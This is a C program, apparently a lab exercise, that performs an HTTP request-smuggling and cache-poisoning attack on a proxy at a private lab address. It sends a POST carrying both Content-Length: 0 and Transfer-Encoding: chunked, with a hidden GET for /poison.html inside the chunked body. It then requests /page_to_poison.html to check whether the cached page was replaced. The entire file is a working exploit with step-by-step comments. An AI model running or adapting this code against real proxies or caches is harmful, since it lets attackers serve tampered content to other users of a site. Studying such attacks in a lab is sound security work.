#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <arpa/inet.h>
#include <sys/socket.h>

#define SERVER_IP "192.168.1.202"
#define SERVER_PORT 8080
#define PROXY_HOST "192.168.1.202:8080"
#define BUFFER_SIZE 4096

//Sends the entire buffer through the socket,
// send() may send fewer bytes than requested, so the function
// keeps sending the remaining bytes until the whole message is sent.
// If send()is interrupted by a signal, the operation is retried.
// Returns 0 on success and -1 if an error occurr
static int send_all(int sockfd, const char *buffer, size_t length)
{
    // Tracks the total number of bytes successfully sent.
    size_t total_sent = 0;

    // Continue until all bytes have been sent.
    while (total_sent < length) {
        // Send the remaining bytes starting from the current position.
        ssize_t sent = send(sockfd, buffer + total_sent,
                            length - total_sent, 0);

        // Handle errors that occur during sending.
        if (sent < 0) {
            // Retry if the system call was interrupted
            if (errno == EINTR) {
                continue;
            }
            perror("send");
            return -1;
        }

        //A return value of 0 means no additional data was sent.
        if (sent == 0) {
            fprintf(stderr, "send returned 0\n");
            return -1;
        }

        // Update the number of bytes that have been sent.
        total_sent += (size_t)sent;
    }

    return 0;
}

// Creates a TCP socket and connects it to the proxy server.
// Configures the socket options, sets the proxy address,
// and establishes the connection.
// Returns  the connected socket descriptor, or -1 on failure.
static int create_connection(void)
{
    // Create a TCP socket using IPv4.
    int sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) {
        perror("socket");
        return -1;
    }

    // Enable address reuse for the socket.
    int opt = 1;
    if (setsockopt(sockfd, SOL_SOCKET, SO_REUSEADDR,
                   &opt, sizeof(opt)) < 0) {
        perror("setsockopt SO_REUSEADDR");
        close(sockfd);
        return -1;
    }

    // Enable port reuse for the socket.
    if (setsockopt(sockfd, SOL_SOCKET, SO_REUSEPORT,
                   &opt, sizeof(opt)) < 0) {
        perror("setsockopt SO_REUSEPORT");
        close(sockfd);
        return -1;
    }

    // Initialize the proxy server address structure.
    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(SERVER_PORT);

    // Convert the proxy IP address from text to binary format.
    if (inet_pton(AF_INET, SERVER_IP, &server_addr.sin_addr) != 1) {
        fprintf(stderr, "Invalid proxy IP address\n");
        close(sockfd);
        return -1;
    }

    // Establish a TCP connection to the proxy server.
    if (connect(sockfd, (struct sockaddr *)&server_addr,
                sizeof(server_addr)) < 0) {
        perror("connect");
        close(sockfd);
        return -1;
    }

    return sockfd;
}

// Main function:
// 1.Establishes a connection to the proxy.
// 2.Builds and sends the first HTTP request.
// 3.Builds and sends the validation request.
// 4. Receivesthe responses from the proxy.
// Returns EXIT_SUCCESS if the program completes successfully,
// or EXIT_FAILURE if an error occurs.
int main(void)
{
    // Establish a connection to the proxy server.
    int sockfd = create_connection();
    if (sockfd < 0) {
        return EXIT_FAILURE;
    }

    // First request: sends a POST request to /doomle.html
    //containing the additional GET request for /poison.html.
    char smuggling_request[512];

    int request_length= snprintf(smuggling_request, sizeof(smuggling_request),
        "POST /doomle.html HTTP/1.1\r\n"
        "Host: %s\r\n"
        "Connection: keep-alive\r\n"
        "Content-Length: 0\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        "4F\r\n" //4F = 79 (is the size of the CHUNK in hexa)
        "GET /poison.html HTTP/1.1\r\n"
        "Host: %s\r\n"
        "Connection: keep-alive\r\n"
        "\r\n" "\r\n" "0\r\n\r\n",
        PROXY_HOST,
        PROXY_HOST
    );

    if (request_length < 0 || (size_t)request_length >= sizeof(smuggling_request)) {
        close(sockfd);
        return EXIT_FAILURE;
    }

    // Send the first HTTP request to the proxy
    if (send_all(sockfd, smuggling_request,
             (size_t)request_length) < 0) {
        close(sockfd);
        return EXIT_FAILURE;
    }

    //Buffer for storing the responses received from the proxy.
    char response[BUFFER_SIZE];
    ssize_t received;

    // Second request: asks the proxy for /page_to_poison.html
    // to check whether the requested page was replaced in the cache.
    char validation_request[256];

    int validation_length = snprintf(validation_request, sizeof(validation_request),
        "GET /page_to_poison.html HTTP/1.1\r\n"
        "Host: %s\r\n"
        "Connection: keep-alive\r\n"
        "\r\n",
        PROXY_HOST 
    );

    if (validation_length < 0 || (size_t)validation_length >= sizeof(validation_request)) {
        close(sockfd);
        return EXIT_FAILURE;
    }

    // Send the validation request through the same connection.
    if (send_all(sockfd, validation_request,
             (size_t)validation_length) < 0) {
        close(sockfd);
        return EXIT_FAILURE;
    }
     
    //Receive the proxy responses until the connection is closed.
    while (1) {
        received = recv(sockfd, response, sizeof(response), 0);

        if (received == 0) {
            break;
        }

        if (received < 0) {
            if (errno == EINTR) {
                continue;
            }

            close(sockfd);
            return EXIT_FAILURE;
        }
    }

    //close the socket and release the connection resources.
    if (close(sockfd) < 0) {
        perror("close");
        return EXIT_FAILURE;
    }

    return EXIT_SUCCESS;
}
